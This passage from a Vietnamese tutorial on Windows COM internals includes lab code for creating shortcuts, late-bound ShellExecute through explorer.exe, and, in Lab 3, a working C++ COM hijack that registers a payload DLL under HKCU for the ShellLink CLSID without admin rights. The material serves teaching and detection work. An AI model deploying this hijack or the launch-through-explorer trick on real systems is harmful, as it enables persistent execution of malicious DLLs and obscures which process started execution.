    link->SetArguments(L"");                              // Tham số dòng lệnh truyền vào (trống)
    link->SetDescription(L"COM lab shortcut");            // Mô tả (tooltip) của shortcut
    link->SetShowCmd(SW_SHOWNORMAL);                      // Trạng thái cửa sổ khi mở (bình thường)

    // 3. Dùng QueryInterface trên chính object đó để xin thêm interface IPersistFile (hỗ trợ lưu file).
    //    IShellLinkW không có hàm Save(), quyền này nằm ở IPersistFile.
    //    Thành công: `file` trỏ tới vtable của IPersistFile, refCount tăng từ 1 -> 2.
    IPersistFile* file = nullptr;
    hr = link->QueryInterface(IID_IPersistFile, (void**)&file);
    if (SUCCEEDED(hr) && file) {
        // IPersistFile::Save(pszFileName, fRemember): lưu shortcut ra đĩa (TRUE = ghi nhớ đường dẫn).
        hr = file->Save(L"C:\\Lab\\notepad.lnk", TRUE);
        file->Release(); // Trả quyền sở hữu IPersistFile (refCount: 2 -> 1)
    }

    // 4. Trả quyền sở hữu IShellLinkW (refCount: 1 -> 0, destructor chạy và giải phóng object)
    link->Release();
    CoUninitialize();
    printf("Save hr=0x%08lX\n", hr);
    return SUCCEEDED(hr) ? 0 : 2;
}
```

### Lab 2 (PowerShell): `Late Binding` (`IDispatch`), `LRPC` Marshaling, and `RCW`

Đoạn PowerShell dưới đây kích hoạt một `out-of-process server` (`Shell.Application`), đi qua `IDispatch` (`Late Binding`), `marshal` 5 tham số qua `LRPC` để `explorer.exe` process tự khởi chạy `calc.exe`, rồi giải phóng `RCW` chủ động:

```powershell
$ErrorActionPreference = "Stop"

# 1. Late Binding: dịch ProgID "Shell.Application" -> CLSID và gọi CoCreateInstance (local server).
#    ole32.dll kết nối tới server process (explorer.exe) và bọc COM proxy trong một RCW.
$shell = New-Object -ComObject Shell.Application

# 2. Gọi method qua IDispatch + proxy: 5 tham số được marshal thành gói NDR và gửi qua LRPC.
#    Stub phía server unmarshal rồi gọi ShellExecute thật để mở calc.exe bằng quyền của explorer.exe.
$shell.ShellExecute("calc.exe", "", "C:\Lab", "open", 1)
Write-Host "ShellExecute dispatched through COM"

# 3. Tương đương IUnknown::Release() trong C++: giải phóng RCW proxy và giảm refCount ngay lập tức
#    thay vì chờ .NET Garbage Collector dọn dẹp.
[void][System.Runtime.InteropServices.Marshal]::ReleaseComObject($shell)
```

### Lab 3 (C++): `COM Hijacking` via `HKCU` Precedence

Đoạn code C++ dưới đây ghi khóa đăng ký vào `HKCU` để chiếm quyền kích hoạt của `CLSID` `{00021401-0000-0000-C000-000000000046}` (`ShellLink`) mà không cần quyền Administrator:

```cpp
#include <windows.h>
#include <stdio.h>

int main() {
    const wchar_t* subkey = L"Software\\Classes\\CLSID\\{00021401-0000-0000-C000-000000000046}\\InprocServer32";
    const wchar_t* dllPath = L"C:\\Lab\\payload.dll";
    HKEY h = nullptr;

    // 1. Mở hoặc tạo mới subkey dưới HKEY_CURRENT_USER (không cần quyền Admin).
    //    REG_OPTION_NON_VOLATILE lưu khóa bền vững trên đĩa qua các lần reboot.
    LONG rc = RegCreateKeyExW(HKEY_CURRENT_USER, subkey, 0, nullptr,
                              REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &h, nullptr);
    if (rc != ERROR_SUCCESS) { printf("RegCreateKeyExW failed %ld\n", rc); return 1; }

    // 2. Ghi đường dẫn payload.dll vào giá trị mặc định (Default / lpValueName = nullptr) của InprocServer32.
    rc = RegSetValueExW(h, nullptr, 0, REG_SZ,
                        (const BYTE*)dllPath, (DWORD)((wcslen(dllPath) + 1) * sizeof(wchar_t)));

    // 3. Khai báo ThreadingModel = "Apartment" (STA) để COM Runtime biết cách đồng bộ hóa thread khi nạp DLL.
    if (rc == ERROR_SUCCESS) {
        rc = RegSetValueExW(h, L"ThreadingModel", 0, REG_SZ,
                            (const BYTE*)L"Apartment", (DWORD)((wcslen(L"Apartment") + 1) * sizeof(wchar_t)));
    }

    // 4. Đóng handle Registry sau khi ghi xong.
    RegCloseKey(h);
    printf("hijack write rc=%ld\n", rc);
    return rc == ERROR_SUCCESS ? 0 : 2;
}
```

Trong `Lab 3`, bộ 3 Win32 Registry API đảm nhiệm việc cài đặt khóa hijack: [[RegCreateKeyExW::Win32 API mở một Registry key có sẵn hoặc tạo mới nếu chưa tồn tại và trả về HKEY handle]], [[RegSetValueExW::Win32 API ghi dữ liệu (như chuỗi REG_SZ) vào một value cụ thể bên trong Registry key đang mở]] (trong đó giá trị `Default` là đường dẫn DLL, còn `ThreadingModel` báo cho COM Runtime biết `apartment` model của DLL), và [[RegCloseKey::Win32 API đóng handle Registry key đang mở để giải phóng tài nguyên hệ thống]].

> **Theory-to-Lab Mapping:**
> 
> - **Lab 1** chứng minh `STA` (`CoInitializeEx`), `InprocServer32` (`CLSCTX_INPROC_SERVER`), `Early Binding` qua `vtable`, chuyển đổi `interface` trên cùng object bằng `QueryInterface` và cân bằng `Release()`.
>     
> - **Lab 2** chứng minh `Late Binding` (`ProgID` → `IDispatch`), `LocalServer32` marshaling qua `LRPC` sang `explorer.exe` (`Process Attribution`), và giải phóng `RCW`.
>     
> - **Lab 3** chứng minh cơ chế ưu tiên `HKCU` trước `HKLM` trong `HKCR` `merged view` để thực hiện `COM Hijacking` ngay với quyền user thường.
>     

---

## Conclusion

Ở bề nổi, COM là một chuẩn `binary ABI` giúp các ngôn ngữ lập trình gọi lẫn nhau thông qua `interface pointer` và `vtable`. Nhưng khi đi sâu vào cơ chế `Activation`, `Marshaling` và `HKCR` `merged view`, COM thực chất là một hệ thống điều phối thực thi `cross-process` cực kỳ linh hoạt của Windows. Hiểu rõ cách `ole32.dll` tra Registry, cách `proxy`/`stub` vận chuyển lời gọi qua `LRPC`, và cách `CCW`/`RCW` nối giữa native và `.NET` là nền tảng bắt buộc để phân tích các kỹ thuật `COM Hijacking`, `Process Attribution` và phát hiện các chuỗi tấn công hiện đại.

